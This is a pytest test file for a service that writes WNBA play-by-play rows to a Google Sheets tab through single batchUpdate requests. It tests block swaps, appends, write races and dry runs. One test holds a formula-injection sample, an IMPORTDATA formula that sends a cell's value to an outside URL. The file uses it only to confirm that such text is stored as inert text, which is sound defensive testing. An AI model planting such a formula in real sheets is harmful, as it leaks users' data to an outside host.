"""
Step 2: the watcher writes only the games that changed, in ONE batchUpdate.

WHY: the full-tab write rewrote every row of the tab on every poll that
changed one game -- 10,000+ rows for the WNBA -- and a full-tab PUT is
retried by sheets.py, which is safe only while nobody else writes. Now a
poll sends one spreadsheets.batchUpdate, built from the tab as re-read
just before it:

- a game already in the tab: its block is deleted and the new rows are
  inserted at the same place, swaps ordered bottom-up so an earlier swap
  never moves a later one;
- a new game: appendCells (fields "userEnteredValue"), which Sheets puts
  after the last row with data in ANY column;
- a game whose rows are not one block: not written; an error asks for a
  manual repair.

A batchUpdate is a POST: never retried. If Google applies it and then
errors, the next poll re-reads the tab and works from what is there.

Plan: .agents/plans/play-by-play-row-writes.md in FirstIQ.app, Step 2.
find_event_rows / build_requests / _cell are ported from bball-bots'
SCRIPTS/wnba_playbyplay_tab.py (the morning job's swap); this repo is
public and cannot import it.

    pip install pytest && python -m pytest tests/ -q
"""

from datetime import datetime, timezone

import pytest

import leagues
import pbp_rows
import sheets
import write_window
import wnba_playbyplay_live as live
from harness import BatchRejected, CommittedThenFailed, FakeWorksheet
from test_live_main import DONE_ROWS, OLD_ROWS, wnba_world
from test_rewrite_safety import EARLIER, EARLIER_TOO, STALE_CAPTURE, TODAYS_ROWS, pbp, poll_world

H = live.PBP_HEADER


def row(eid, n, k="N"):
    return [eid, "2026-09-17", "X @ Y", "1", f"{n}:00", str(n * 60), "T", "0", "0", f"{eid} play {n}", k]


def at(hh, mm, ss=0):
    return datetime(2026, 9, 17, hh, mm, ss, tzinfo=timezone.utc)


def clock(monkeypatch, when):
    monkeypatch.setattr(live, "utc_now", lambda: when)


def kinds(world):
    """The request kinds of every batchUpdate sent to Play By Play."""
    return [[next(iter(r)) for r in batch] for batch in pbp(world).batches]


# --- ported from bball-bots: find_event_rows -----------------------------------


class TestFindEventRows:
    VALUES = [H, row("A", 9), row("A", 8), row("E1", 9), row("E1", 8), row("E1", 7), row("B", 9)]

    def test_the_block_in_1_based_sheet_rows(self):
        assert pbp_rows.find_event_rows(self.VALUES, "E1") == (4, 6)
        assert pbp_rows.find_event_rows(self.VALUES, "A") == (2, 3)
        assert pbp_rows.find_event_rows(self.VALUES, "B") == (7, 7)

    def test_an_absent_event_is_refused(self):
        with pytest.raises(pbp_rows.RowBlockError, match="has no rows"):
            pbp_rows.find_event_rows(self.VALUES, "Z")

    def test_split_rows_are_refused(self):
        with pytest.raises(pbp_rows.SplitBlock, match="not contiguous"):
            pbp_rows.find_event_rows([*self.VALUES, row("E1", 1)], "E1")

    def test_the_header_is_never_a_game(self):
        with pytest.raises(pbp_rows.RowBlockError):
            pbp_rows.find_event_rows([H], "Event ID")


# --- ported from bball-bots: build_requests and _cell ---------------------------


class TestBuildRequests:
    def test_delete_insert_and_write_the_block(self):
        reqs = pbp_rows.build_requests(7, 4, 6, [["E1", 1, "10:00"], ["E1", 1, "9:00"]])
        assert reqs == [
            {"deleteDimension": {"range": {"sheetId": 7, "dimension": "ROWS", "startIndex": 3, "endIndex": 6}}},
            {"insertDimension": {"range": {"sheetId": 7, "dimension": "ROWS", "startIndex": 3, "endIndex": 5},
                                 "inheritFromBefore": False}},
            {"updateCells": {"start": {"sheetId": 7, "rowIndex": 3, "columnIndex": 0},
                             "rows": [{"values": [pbp_rows._cell(v) for v in r]}
                                      for r in [["E1", 1, "10:00"], ["E1", 1, "9:00"]]],
                             "fields": "userEnteredValue"}},
        ]

    def test_applied_to_the_tab_it_replaces_the_block_and_nothing_else(self):
        values = [H, row("A", 9), row("A", 8), row("E1", 9), row("E1", 8), row("E1", 7), row("B", 9), row("B", 8)]
        ws = FakeWorksheet("Play By Play", values, sheet_id=7)
        ws.batch_update(pbp_rows.build_requests(7, 4, 6, [row("E1", 10), row("E1", 5)]))
        assert ws.values == [H, row("A", 9), row("A", 8), row("E1", 10), row("E1", 5), row("B", 9), row("B", 8)]


class TestTypedCells:
    """The same typing today's new rows get from values.update RAW."""

    def test_numbers_stay_numbers_and_text_stays_text(self):
        assert pbp_rows._cell(600) == {"userEnteredValue": {"numberValue": 600}}
        assert pbp_rows._cell("9:41") == {"userEnteredValue": {"stringValue": "9:41"}}
        assert pbp_rows._cell("401") == {"userEnteredValue": {"stringValue": "401"}}  # an Event ID is text

    def test_a_blank_is_an_empty_string_never_skipped(self):
        assert pbp_rows._cell(None) == {"userEnteredValue": {"stringValue": ""}}
        assert pbp_rows._cell("") == {"userEnteredValue": {"stringValue": ""}}

    def test_a_bool_is_not_a_number(self):
        assert pbp_rows._cell(True) == {"userEnteredValue": {"stringValue": "True"}}

    @pytest.mark.parametrize("text", ['=IMPORTDATA("https://example.com/?"&A1)', "+1", "-2", "@x"])
    def test_text_that_looks_like_a_formula_is_stored_as_text(self, text):
        assert pbp_rows._cell(text) == {"userEnteredValue": {"stringValue": text}}
        ws = FakeWorksheet("t", [H], sheet_id=1)
        ws.batch_update([{"appendCells": {"sheetId": 1, "rows": [{"values": [pbp_rows._cell(text)]}],
                                          "fields": "userEnteredValue"}}])
        assert ws.values[1] == [text] and ws.formulas == []


# --- the fake obeys the batchUpdate rules -----------------------------------------


class TestTheFakeBatch:
    def append(self, ws, *rows):
        ws.batch_update([{"appendCells": {"sheetId": ws.id, "fields": "userEnteredValue",
                                          "rows": [{"values": [pbp_rows._cell(v) for v in r]} for r in rows]}}])

    def test_append_uses_the_last_row_with_data_not_the_grid(self):
        ws = FakeWorksheet("t", [H, row("A", 9)], row_count=5000, sheet_id=1)
        self.append(ws, row("B", 9))
        assert ws.values == [H, row("A", 9), row("B", 9)]
        assert ws.row_count == 5000

    def test_append_skips_an_internal_gap(self):
        ws = FakeWorksheet("t", [H, row("A", 9), [""] * 11, row("C", 9)], sheet_id=1)
        self.append(ws, row("B", 9))
        assert ws.values == [H, row("A", 9), [""] * 11, row("C", 9), row("B", 9)]

    def test_append_goes_below_data_in_another_column(self):
        note = [""] * 12 + ["a note in M"]
        ws = FakeWorksheet("t", [H, row("A", 9), [], note], sheet_id=1)
        self.append(ws, row("B", 9))
        assert ws.values[4] == row("B", 9)

    def test_append_grows_a_full_grid(self):
        ws = FakeWorksheet("t", [H, row("A", 9)], row_count=2, sheet_id=1)
        self.append(ws, row("B", 9), row("B", 8))
        assert ws.row_count == 4 and ws.values[-1] == row("B", 8)

    def test_a_batch_with_one_bad_request_changes_nothing(self):
        ws = FakeWorksheet("t", [H, row("A", 9)], row_count=2, sheet_id=1)
        with pytest.raises(BatchRejected):
            ws.batch_update([
                {"appendCells": {"sheetId": 1, "fields": "userEnteredValue",
                                 "rows": [{"values": [pbp_rows._cell("x")]}]}},
                {"deleteDimension": {"range": {"sheetId": 1, "dimension": "ROWS",
                                               "startIndex": 50, "endIndex": 60}}},
            ])
        assert ws.values == [H, row("A", 9)] and ws.row_count == 2


# --- one poll, one batchUpdate ---------------------------------------------------


def test_a_poll_that_changes_one_game_sends_one_batch_update_and_no_full_tab_write(monkeypatch):
    world = poll_world([H, *EARLIER, *STALE_CAPTURE]).run(monkeypatch)

    assert pbp(world).writes == ["batch_update"]
    assert kinds(world) == [["deleteDimension", "insertDimension", "updateCells"]]
    assert world.tab("Play By Play") == [H, *EARLIER, *TODAYS_ROWS]


def test_unrelated_rows_stay_byte_for_byte_where_they_were(monkeypatch):
    """501 sits between two earlier games. Only its block changes: the rows
    above and below it are not rewritten, not moved, not re-typed."""
    world = poll_world([H, *EARLIER_TOO, *STALE_CAPTURE, *EARLIER])
    above = pbp(world).values[1:4]
    below = pbp(world).values[9:11]

    world.run(monkeypatch)

    tab = pbp(world).values
    assert tab == [H, *EARLIER_TOO, *TODAYS_ROWS, *EARLIER]
    assert all(a is b for a, b in zip(tab[1:4], above)), "a row above the swap was rewritten"
    assert all(a is b for a, b in zip(tab[7:9], below)), "a row below the swap was rewritten"
    assert all(type(c) is str for r in tab[7:9] for c in r)


def test_a_game_that_grows_is_swapped_in_place(monkeypatch):
    one_row = [STALE_CAPTURE[0]]
    world = poll_world([H, *EARLIER_TOO, *one_row, *EARLIER]).run(monkeypatch)
    assert world.tab("Play By Play") == [H, *EARLIER_TOO, *TODAYS_ROWS, *EARLIER]


def test_a_game_that_shrinks_leaves_nothing_of_its_old_rows(monkeypatch):
    world = poll_world([H, *EARLIER, *STALE_CAPTURE, *EARLIER_TOO]).run(monkeypatch)
    tab = world.tab("Play By Play")
    assert tab == [H, *EARLIER, *TODAYS_ROWS, *EARLIER_TOO]
    assert not any("stale" in str(c) for r in tab for c in r)


def two_saved_games_world():
    """wnba_world with 401 and 406 already saved (stale), apart."""
    world = wnba_world()
    stale_401 = [["401", "2026-09-17", "CON @ ATL", "1", "10:00", "600", "Atlanta Dream", "0", "0", "stale 401", "N"]] * 2
    stale_406 = [["406", "2026-09-17", "IN @ LA", "1", "9:40", "580", "Los Angeles Sparks", "0", "0", "stale 406", "N"]] * 3
    world.spreadsheet.tabs["Play By Play"].values = [list(r) for r in
                                                     [H, *stale_401, *OLD_ROWS, *stale_406, *DONE_ROWS]]
    return world


def test_two_games_in_one_poll_one_batch_swapped_bottom_up(monkeypatch):
    world = two_saved_games_world().run(monkeypatch)

    tab = world.tab("Play By Play")
    assert [r[0] for r in tab[1:]] == ["401"] * 4 + ["399"] * 2 + ["406"] * 2 + ["405"] * 3
    assert tab[5:7] == OLD_ROWS and tab[9:] == DONE_ROWS
    assert len(pbp(world).batches) == 1
    starts = [r["deleteDimension"]["range"]["startIndex"] for r in pbp(world).batches[0] if "deleteDimension" in r]
    assert starts == sorted(starts, reverse=True) == [5, 1], "the lower block must be swapped first"


def test_a_new_game_is_appended_after_the_data_with_typed_cells(monkeypatch):
    world = wnba_world().run(monkeypatch)   # 401 and 406 are new; 399 and 405 are saved

    assert kinds(world) == [["appendCells", "appendCells"]]
    for request in pbp(world).batches[0]:
        assert request["appendCells"]["fields"] == "userEnteredValue"
    assert world.tab("Play By Play")[1:6] == [*OLD_ROWS, *DONE_ROWS]
    assert [r[0] for r in world.tab("Play By Play")[6:]] == ["401"] * 4 + ["406"] * 2
    assert world.tab("Play By Play")[6][5] == 600 and world.tab("Play By Play")[6][4] == "10:00"


def test_empty_grid_headroom_does_not_move_the_append(monkeypatch):
    world = poll_world([H, *EARLIER])
    pbp(world).row_count = 5000
    world.run(monkeypatch)
    assert world.tab("Play By Play") == [H, *EARLIER, *TODAYS_ROWS]
    assert pbp(world).row_count == 5000


def test_an_internal_gap_is_left_alone_and_not_filled(monkeypatch):
    gap = [""] * 11
    world = poll_world([H, *EARLIER_TOO, gap, gap, *EARLIER]).run(monkeypatch)
    assert world.tab("Play By Play") == [H, *EARLIER_TOO, gap, gap, *EARLIER, *TODAYS_ROWS]


def test_data_in_another_column_moves_the_append_below_it(monkeypatch):
    note = [""] * 13 + ["a note in N"]
    world = poll_world([H, *EARLIER, [], [], note]).run(monkeypatch)
    tab = world.tab("Play By Play")
    assert tab[:3] == [H, *EARLIER] and tab[5] == note
    assert tab[6:] == TODAYS_ROWS


def test_a_full_grid_is_grown_by_the_write_itself(monkeypatch):
    world = poll_world([H, *EARLIER])
    pbp(world).row_count = 3
    world.run(monkeypatch)
    assert pbp(world).writes == ["batch_update"]          # no separate resize
    assert world.tab("Play By Play") == [H, *EARLIER, *TODAYS_ROWS]
    assert pbp(world).row_count >= 6


def test_a_rejected_batch_changes_nothing_and_the_next_poll_writes(monkeypatch):
    before = [H, *EARLIER_TOO, *STALE_CAPTURE, *EARLIER]
    world = poll_world(before)
    pbp(world).fail_on = "batch_update"

    with pytest.raises(RuntimeError):
        world.run(monkeypatch)
    assert world.tab("Play By Play") == before
    assert len(pbp(world).batches) == 1, "a POST must never be sent twice"

    pbp(world).fail_on = None
    world.run(monkeypatch)
    assert world.tab("Play By Play") == [H, *EARLIER_TOO, *TODAYS_ROWS, *EARLIER]


@pytest.mark.parametrize("saved", ["new", "swapped"])
def test_a_batch_that_commits_then_errors_converges_on_the_next_poll(monkeypatch, saved):
    before = [H, *EARLIER] if saved == "new" else [H, *STALE_CAPTURE, *EARLIER]
    expected = [H, *EARLIER, *TODAYS_ROWS] if saved == "new" else [H, *TODAYS_ROWS, *EARLIER]
    world = poll_world(before)
    pbp(world).commit_then_fail_on = "batch_update"

    with pytest.raises(CommittedThenFailed):
        world.run(monkeypatch)
    assert world.tab("Play By Play") == expected
    assert len(pbp(world).batches) == 1, "a POST must never be sent twice"

    pbp(world).commit_then_fail_on = None
    world.run(monkeypatch)
    assert world.tab("Play By Play") == expected      # no duplicate block
    assert len(pbp(world).batches) == 1               # the re-fetch reads the same: nothing to send


def test_a_split_game_is_skipped_with_an_error_asking_for_a_manual_repair(monkeypatch, capsys):
    monkeypatch.setenv("MAIN_PIPELINE_DISPATCH_TOKEN", "test-token")
    split = [H, STALE_CAPTURE[0], *EARLIER, *STALE_CAPTURE[1:]]
    world = poll_world(split).run(monkeypatch)

    out = capsys.readouterr().out
    assert world.tab("Play By Play") == split
    assert pbp(world).writes == []
    assert "::error::WNBA: event 501's rows in 'Play By Play' are not one block" in out
    assert "repair it by hand" in out
    assert not any("live-grading" in url for url in world.dispatched), "graded off rows that were not written"


def test_a_split_game_does_not_stop_the_others(monkeypatch, capsys):
    world = two_saved_games_world()
    tab = world.spreadsheet.tabs["Play By Play"]
    tab.values.append(list(tab.values[1]))   # a stray 401 row at the bottom
    world.run(monkeypatch)

    out = capsys.readouterr().out
    assert "event 401's rows" in out and "not one block" in out
    assert [r[0] for r in world.tab("Play By Play")[1:]].count("406") == 2
    assert [r[9] for r in world.tab("Play By Play")[1:]].count("stale 401") == 3


def test_a_game_saved_since_the_first_read_is_swapped_not_appended_twice(monkeypatch):
    """501 was not on the tab at the poll's first read; by the re-read just
    before the write it is (an earlier poll's write that landed late). It
    is swapped, never appended a second time."""
    world = poll_world([H, *EARLIER])
    tab = pbp(world)
    real = tab.get_all_values
    reads = []

    def get_all_values():
        reads.append(1)
        if len(reads) == 2:
            tab.values = [H, *EARLIER, *STALE_CAPTURE]
        return real()

    tab.get_all_values = get_all_values
    world.run(monkeypatch)
    assert world.tab("Play By Play") == [H, *EARLIER, *TODAYS_ROWS]


# --- the read-back check -----------------------------------------------------------


def test_a_clean_write_reports_the_check_passed(monkeypatch, capsys):
    poll_world([H, *EARLIER_TOO, *STALE_CAPTURE, *EARLIER]).run(monkeypatch)
    out = capsys.readouterr().out
    line = next(ln for ln in out.splitlines() if ln.startswith("Play By Play write [wnba]"))
    assert "1 swapped, 0 appended" in line and "read back 8" in line and "check passed" in line
    assert "::error::" not in out


def tamper_after_commit(ws, change):
    real = ws.batch_update

    def batch_update(requests):
        real(requests)
        change(ws.values)

    ws.batch_update = batch_update


def test_another_games_row_changed_is_an_error_not_a_retry(monkeypatch, capsys):
    world = poll_world([H, *EARLIER_TOO, *STALE_CAPTURE, *EARLIER])
    tamper_after_commit(pbp(world), lambda values: values.pop(2))   # one of 398's rows is gone

    world.run(monkeypatch)

    out = capsys.readouterr().out
    assert "::error::WNBA: 'Play By Play' read-back" in out and "398" in out
    assert len(pbp(world).batches) == 1


def test_a_written_game_that_reads_back_wrong_is_an_error(monkeypatch, capsys):
    world = poll_world([H, *EARLIER, *STALE_CAPTURE])
    tamper_after_commit(pbp(world), lambda values: values.append(list(values[3])))   # 501 now split

    world.run(monkeypatch)

    out = capsys.readouterr().out
    assert "::error::WNBA: 'Play By Play' read-back" in out and "501" in out
    assert len(pbp(world).batches) == 1


# --- the clock window and the time budget ------------------------------------------


def test_the_budget_is_one_post_that_is_never_retried():
    assert live.PBP_WRITE_BUDGET_SECONDS == sheets.worst_case_seconds(retried=False) == 60
    assert "POST" not in sheets._RETRYABLE_METHODS


@pytest.mark.parametrize("when, writes", [(at(9, 59, 0), True), (at(9, 59, 1), False)],
                         ids=["60s-left", "59s-left"])
def test_the_write_starts_only_if_it_can_finish_inside_the_window(monkeypatch, when, writes):
    world = poll_world([H, *EARLIER])
    clock(monkeypatch, when)
    world.run(monkeypatch)
    assert (pbp(world).writes == ["batch_update"]) is writes


def test_no_write_outside_the_window(monkeypatch, capsys):
    before = [H, *EARLIER, *STALE_CAPTURE]
    world = poll_world(before)
    clock(monkeypatch, at(12, 0))
    world.run(monkeypatch)
    assert pbp(world).writes == [] and pbp(world).batches == []
    assert world.tab("Play By Play") == before
    assert "::warning::WNBA: NOT writing 'Play By Play'" in capsys.readouterr().out


# --- held response (a): a higher block shrinks between the read and the swap ---

# Review finding B1. The morning job shrinks 399 (the block ABOVE 501) after
# the watcher's re-read and before its batchUpdate lands. The watcher's row
# numbers for 501 are now one too low: its delete takes 501's rows 2-5 and
# 398's FIRST row. Bottom-up ordering only protects one writer's own batch.


def run_the_shrink_race(monkeypatch, when):
    world = poll_world([H, *EARLIER, *STALE_CAPTURE, *EARLIER_TOO])
    morning_wrote = []

    def morning_job(ws=None):
        if morning_wrote:
            return
        allowed, _ = write_window.may_write(leagues.WNBA.morning_job_pbp_window, when, 0)
        morning_wrote.append(allowed)
        if allowed:
            tab = pbp(world)
            del tab.values[2]          # 399: two rows become one
            tab.row_count -= 1

    pbp(world).before_batch = morning_job
    clock(monkeypatch, when)
    world.run(monkeypatch)
    morning_job()                      # the watcher wrote nothing: the morning job runs after
    return world.tab("Play By Play"), morning_wrote[0]


@pytest.mark.parametrize("when", [at(12, 0), at(11, 0), at(23, 12)],
                         ids=["morning-window", "manual-run-at-11", "watcher-window"])
def test_a_shrinking_higher_block_never_costs_another_game_a_row(monkeypatch, when):
    tab, morning_wrote = run_the_shrink_race(monkeypatch, when)

    assert all(r in tab for r in EARLIER_TOO), "398 lost a row"
    if morning_wrote:
        assert tab == [H, EARLIER[0], *STALE_CAPTURE, *EARLIER_TOO]
    else:
        assert tab == [H, *EARLIER, *TODAYS_ROWS, *EARLIER_TOO]


def test_control_without_the_window_check_398_loses_a_row(monkeypatch):
    """The same race with the watcher's window check removed: the test above
    fails. So it can fail, and does without Step 0."""
    monkeypatch.setattr(live, "pbp_window_check", lambda *args, **kwargs: True)

    tab, morning_wrote = run_the_shrink_race(monkeypatch, at(12, 0))

    assert morning_wrote
    assert not all(r in tab for r in EARLIER_TOO)


# --- the dry run ---------------------------------------------------------------------


@pytest.fixture
def dry(monkeypatch):
    monkeypatch.setenv("FIRSTIQ_DRY_RUN", "1")


def test_a_dry_run_prints_the_requests_and_sends_nothing(monkeypatch, dry, capsys):
    world = poll_world([H, *EARLIER, *STALE_CAPTURE]).run(monkeypatch)
    out = capsys.readouterr().out
    assert pbp(world).batches == [] and world.writes() == {}
    assert "DRY RUN: would send ONE batchUpdate to 'Play By Play' (3 request(s)): 1 game(s) swapped, " \
           "0 appended" in out
    assert '"deleteDimension"' in out and '"startIndex": 3, "endIndex": 8' in out
    assert '"updateCells"' in out and "Player Two makes driving layup" in out


def test_a_dry_run_reports_every_game_is_one_block(monkeypatch, dry, capsys):
    poll_world([H, *EARLIER_TOO, *EARLIER]).run(monkeypatch)
    out = capsys.readouterr().out
    assert "DRY RUN: 'Play By Play' holds 5 data row(s) for 2 game(s); every game is one block: yes" in out
    assert "DRY RUN: data outside columns A:K: none" in out


def test_a_dry_run_reports_a_split_game_and_data_outside_a_to_k(monkeypatch, dry, capsys):
    noted = [*EARLIER[1], "", "a note in M"]
    poll_world([H, EARLIER[0], *EARLIER_TOO, noted]).run(monkeypatch)
    out = capsys.readouterr().out
    assert "every game is one block: NO -- 1 game(s) split: 399 (rows 2-6, 2 row(s))" in out
    assert "DRY RUN: data outside columns A:K: 1 row(s): 6" in out


def test_a_dry_run_on_a_quiet_poll_still_reports_the_tab(monkeypatch, dry, capsys):
    """Nothing to write (no game tipped): the blocks are still checked, so a
    dry run on any day answers the NBA tab's contiguity question."""
    world = poll_world([H, *EARLIER])
    world.events = []
    world.run(monkeypatch)
    assert "every game is one block: yes" in capsys.readouterr().out
